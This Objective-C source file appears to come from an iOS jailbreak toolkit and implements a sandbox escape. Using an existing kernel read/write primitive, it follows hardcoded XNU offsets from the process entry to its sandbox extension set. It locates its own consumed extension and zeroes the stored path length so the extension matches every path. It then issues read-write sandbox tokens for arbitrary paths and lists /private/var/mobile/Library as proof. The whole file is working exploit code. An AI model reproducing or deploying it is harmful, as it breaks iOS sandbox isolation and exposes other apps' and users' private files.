#import "sandbox_token.h"
#import "krw_private.h"

#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach_time.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kReadWriteClass = "com.apple.app-sandbox.read-write";

// XNU iOS 27 object graph:
//   pid hash bucket -> proc (+0xa0 pid hash link)
//   proc + 0x60  p_pid
//   proc + 0x18  p_proc_ro
//   proc_ro + 0x08  pr_task
//   proc_ro + 0x30  p_ucred
//   ucred + 0x78    cr_label
//   label + 0x10    l_perpolicy[1] (sandbox)
//   sandbox + 0x10  extension set
//   sandbox kext layout:
//     set + 8 * (0..8)        class buckets (djb2(class) % 9)
//     class node {next, extension list, class name}
//     extension + 0x00 next, +0x36 type (0 = file), +0x40 path, +0x48 length
static const uint64_t kPointerTagMask = UINT64_C(0x0f00000000000000);
static const uint32_t kProcPidOffset = 0x60;
static const uint32_t kProcPidHashLinkOffset = 0xa0;
static const uint32_t kProcROOffset = 0x18;
static const uint32_t kProcROTaskOffset = 0x08;
static const uint32_t kProcROUcredOffset = 0x30;
static const uint32_t kCredLabelOffset = 0x78;
static const uint32_t kLabelSandboxOffset = 0x10;
static const uint64_t kSandboxExtensionSetOffset = 0x10;
static const unsigned kExtensionBucketCount = 9;
static const uint64_t kClassNodeListOffset = 0x08;
static const uint64_t kExtensionTypeOffset = 0x36;
static const uint64_t kExtensionPathOffset = 0x40;
static const uint64_t kExtensionLengthOffset = 0x48;
static const unsigned kMaximumListLength = 4096;

static uint64_t ElapsedMilliseconds(uint64_t start) {
    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    return (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000000ULL);
}

typedef struct {
    krw_log_block_t logger;
    NSString *failure;
    unsigned reads;
    uint32_t kernelVABits;
} SandboxWalk;

static void Log(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void Log(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                            arguments:arguments];
    va_end(arguments);
    if (walk->logger) walk->logger([@"[SBX] " stringByAppendingString:line]);
}

static BOOL Fail(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static BOOL Fail(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    walk->failure = [[NSString alloc] initWithFormat:format
                                           arguments:arguments];
    va_end(arguments);
    Log(walk, @"FAIL %@", walk->failure);
    return NO;
}

static uint64_t Canonicalize(uint64_t value, uint32_t bits) {
    if (bits != 39 && bits != 42) return 0;
    uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t sign = UINT64_C(1) << (bits - 1);
    value &= mask;
    if (value & sign) value |= ~mask;
    return value;
}

static uint64_t PointerForAccess(uint64_t raw, uint32_t bits) {
    uint64_t canonical = Canonicalize(raw, bits);
    return bits == 42 ?
        (canonical & ~kPointerTagMask) | (raw & kPointerTagMask) : canonical;
}

static BOOL IsKernelPointer(uint64_t value, uint32_t bits) {
    uint64_t canonical = Canonicalize(value, bits);
    if (!canonical) return NO;
    uint64_t top = canonical >> 32;
    return bits == 39 ?
        top >= UINT64_C(0xffffffc0) && top <= UINT64_C(0xfffffff0) :
        top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffeff);
}

static BOOL Read(SandboxWalk *walk, uint64_t address, void *out, size_t size,
                 const char *what) {
    if (!address || !IsKernelPointer(address, walk->kernelVABits)) {
        return Fail(walk, @"%s: 0x%llx is not a kernel address", what, address);
    }
    ++walk->reads;
    if (krw_kreadbuf(address, out, size) != KRWStatusOK) {
        return Fail(walk, @"%s: read 0x%llx failed: %@", what, address,
                    krw_last_error());
    }
    return YES;
}

static BOOL ReadPointer(SandboxWalk *walk, uint64_t address, uint64_t *out,
                        const char *what) {
    uint64_t raw = 0;
    if (!Read(walk, address, &raw, sizeof raw, what)) return NO;
    uint64_t pointer = PointerForAccess(raw, walk->kernelVABits);
    if (!IsKernelPointer(pointer, walk->kernelVABits)) {
        return Fail(walk, @"%s: invalid pointer 0x%016llx", what, raw);
    }
    *out = pointer;
    return YES;
}

static uint32_t PIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static BOOL ResolveProcess(SandboxWalk *walk, KRWProcessInfo *info) {
    if (info) memset(info, 0, sizeof(*info));
    KRWInfo krwInfo = krw_info();
    if (!krw_is_ready() || krwInfo.kernelBase == 0) {
        return Fail(walk, @"kernel read/write is unavailable");
    }
    uint32_t bits = (krwInfo.kernelBase >> 40) == 0xffffff ? 39 : 42;
    walk->kernelVABits = bits;

    uint64_t descriptorAddress = 0;
    int status = krw_pid_hash_descriptor(&descriptorAddress);
    if (status != KRWStatusOK || descriptorAddress == 0) {
        return Fail(walk, @"PID-hash descriptor unavailable: %@",
                    krw_last_error());
    }
    uint64_t descriptor = 0;
    if (!Read(walk, descriptorAddress, &descriptor, sizeof descriptor,
              "pid hash descriptor")) return NO;
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        return Fail(walk, @"PID-hash descriptor has invalid shift %u", shift);
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        return Fail(walk, @"PID-hash descriptor has invalid mask 0x%llx", mask);
    }
    uint64_t table = PointerForAccess(descriptor, bits);
    if (!IsKernelPointer(table, bits)) {
        return Fail(walk, @"PID-hash table address 0x%016llx is invalid",
                    table);
    }
    uint64_t index =
        (uint64_t)(PIDHash((uint32_t)getpid()) & (uint32_t)mask);
    uint64_t rawLink = 0;
    if (!Read(walk, table + index * sizeof(uint64_t), &rawLink,
              sizeof rawLink, "pid hash bucket")) return NO;
    uint64_t proc = 0;
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = PointerForAccess(rawLink, bits);
        if (!IsKernelPointer(link, bits) || link < kProcPidHashLinkOffset) {
            return Fail(walk, @"PID-hash chain pointer 0x%016llx is invalid",
                        link);
        }
        uint64_t candidate = link - kProcPidHashLinkOffset;
        uint32_t pid = UINT32_MAX;
        if (!Read(walk, candidate + kProcPidOffset, &pid, sizeof pid,
                  "candidate pid")) return NO;
        if (pid == (uint32_t)getpid()) {
            proc = candidate;
            break;
        }
        if (!Read(walk, link, &rawLink, sizeof rawLink, "pid hash next")) {
            return NO;
        }
    }
    if (!proc) {
        return Fail(walk, @"pid %d is absent from its kernel hash bucket",
                    getpid());
    }

    uint64_t procRO = 0, task = 0, ucred = 0, label = 0, sandbox = 0;
    if (!ReadPointer(walk, proc + kProcROOffset, &procRO, "proc_ro") ||
        !ReadPointer(walk, procRO + kProcROTaskOffset, &task, "task") ||
        !ReadPointer(walk, procRO + kProcROUcredOffset, &ucred, "ucred") ||
        !ReadPointer(walk, ucred + kCredLabelOffset, &label, "cr_label") ||
        !ReadPointer(walk, label + kLabelSandboxOffset, &sandbox,
                     "sandbox slot")) {
        return NO;
    }
    Log(walk,
        @"proc 0x%llx pid %d -> proc_ro 0x%llx -> task 0x%llx ucred 0x%llx "
         "label 0x%llx sandbox 0x%llx",
        proc, getpid(), procRO, task, ucred, label, sandbox);
    if (info) {
        info->kernelVABits = bits;
        info->proc = proc;
        info->procRO = procRO;
        info->task = task;
        info->ucred = ucred;
        info->label = label;
        info->sandbox = sandbox;
    }
    return YES;
}

BOOL krw_resolve_self_process(KRWProcessInfo *info,
                              krw_log_block_t logger, NSString **failure) {
    SandboxWalk walk = {.logger = logger};
    BOOL resolved = ResolveProcess(&walk, info);
    if (failure) *failure = walk.failure;
    return resolved;
}

// The consumed extension for `path`: a file extension whose stored path has
// exactly this length and these bytes.
static BOOL FindExtension(SandboxWalk *walk, uint64_t set, const char *path,
                          uint64_t *extensionOut) {
    const uint64_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < kExtensionBucketCount; ++bucket) {
        uint64_t node = 0;
        if (!ReadPointer(walk, set + 8 * bucket, &node, "class bucket")) {
            return NO;
        }
        for (unsigned n = 0; node && n < kMaximumListLength; ++n) {
            uint64_t extension = 0;
            if (!ReadPointer(walk, node + kClassNodeListOffset, &extension,
                             "class extensions")) return NO;
            for (unsigned e = 0; extension && e < kMaximumListLength; ++e) {
                uint64_t fields[2] = {0, 0};  // path pointer, length
                uint8_t type = 0xff;
                if (!Read(walk, extension + kExtensionTypeOffset, &type, 1,
                          "extension type") ||
                    !Read(walk, extension + kExtensionPathOffset, fields,
                          sizeof fields, "extension path")) return NO;
                if (type == 0 && fields[1] == wanted) {
                    char stored[PATH_MAX] = {0};
                    uint64_t storedPath =
                        PointerForAccess(fields[0], walk->kernelVABits);
                    if (wanted < sizeof stored &&
                        IsKernelPointer(storedPath, walk->kernelVABits) &&
                        Read(walk, storedPath, stored, (size_t)wanted,
                             "extension path bytes") &&
                        !memcmp(stored, path, (size_t)wanted)) {
                        *extensionOut = extension;
                        Log(walk, @"extension 0x%llx bucket %u length %llu",
                            extension, bucket, wanted);
                        return YES;
                    }
                    if (walk->failure) return NO;
                }
                if (!ReadPointer(walk, extension, &extension,
                                 "extension next")) return NO;
            }
            if (!ReadPointer(walk, node, &node, "class next")) return NO;
        }
    }
    return Fail(walk, @"own container extension not found in the set");
}

// Clear the extension's path length. A zero-only exact store is safe on the
// tagged heap allocation; releasing the handle afterwards frees the record.
static BOOL ClearLength(SandboxWalk *walk, uint64_t extension) {
    const uint64_t address = extension + kExtensionLengthOffset;
    if (krw_kwrite64_exact(address, 0) != KRWStatusOK) {
        return Fail(walk, @"length clear failed: %@", krw_last_error());
    }
    uint64_t check = ~0ULL;
    if (!Read(walk, address, &check, sizeof check, "length readback")) {
        return NO;
    }
    if (check != 0) {
        return Fail(walk, @"length readback 0x%llx after clear", check);
    }
    return YES;
}

NSDictionary<NSString *, NSString *> *krw_sandbox_issue_tokens(
    NSArray<NSString *> *paths, krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableDictionary<NSString *, NSString *> *tokens =
        [NSMutableDictionary dictionary];
    const uint64_t start = mach_absolute_time();

    // 1. An ordinary extension for a directory this process already owns.
    char resolved[PATH_MAX];
    NSString *temporary = [NSTemporaryDirectory()
        stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    size_t ownLength = strlen(own);
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') {
        ownPath[--ownLength] = 0;
    }
    char *ownToken = sandbox_extension_issue_file(kReadWriteClass, ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        Fail(walk, @"could not consume an extension for %s (errno %d)",
             ownPath, errno);
        if (failure) *failure = walk->failure;
        return nil;
    }
    Log(walk, @"own extension consumed for %s (handle %lld)", ownPath, handle);

    // 2. Walk the live kernel graph to the consumed extension.
    KRWProcessInfo process = {0};
    uint64_t set = 0, extension = 0;
    BOOL patched = NO;
    BOOL located = ResolveProcess(walk, &process) &&
        ReadPointer(walk, process.sandbox + kSandboxExtensionSetOffset, &set,
                    "extension set");
    if (located) {
        Log(walk, @"extension set 0x%llx", set);
        located = FindExtension(walk, set, ownPath, &extension);
    }

    // 3. Length zero: the extension becomes a prefix of every path.
    const BOOL dryRun = [NSProcessInfo.processInfo.arguments
        containsObject:@"--sbx-dry"];
    if (located && dryRun) {
        Log(walk, @"dry run: extension located, nothing written");
    }
    if (located && !dryRun && ClearLength(walk, extension)) {
        patched = YES;
        for (NSString *path in paths) {
            errno = 0;
            char *token = sandbox_extension_issue_file(
                kReadWriteClass, path.fileSystemRepresentation, 0);
            if (token) {
                tokens[path] = @(token);
                free(token);
                Log(walk, @"token issued for %@", path);
            } else {
                Log(walk, @"token for %@ refused (errno %d)", path, errno);
            }
        }
        // Non-destructive proof while the extension is wide open.
        DIR *directory = opendir("/private/var/mobile/Library");
        unsigned entries = 0;
        if (directory) {
            while (readdir(directory)) ++entries;
            closedir(directory);
        }
        Log(walk, @"/private/var/mobile/Library: %@",
            directory ? [NSString stringWithFormat:@"readable, %u entries",
                entries] : [NSString stringWithFormat:@"denied (errno %d)",
                errno]);
    }

    // 4. Releasing the handle frees the (now wide-open) record, so nothing
    //    of the patch outlives this call.
    int released = sandbox_extension_release(handle);
    Log(walk, @"own extension released=%d patched=%d", released == 0, patched);

    Log(walk, @"%lu token(s), %u kernel reads, %llu ms",
        (unsigned long)tokens.count, walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return tokens.count ? tokens : nil;
}
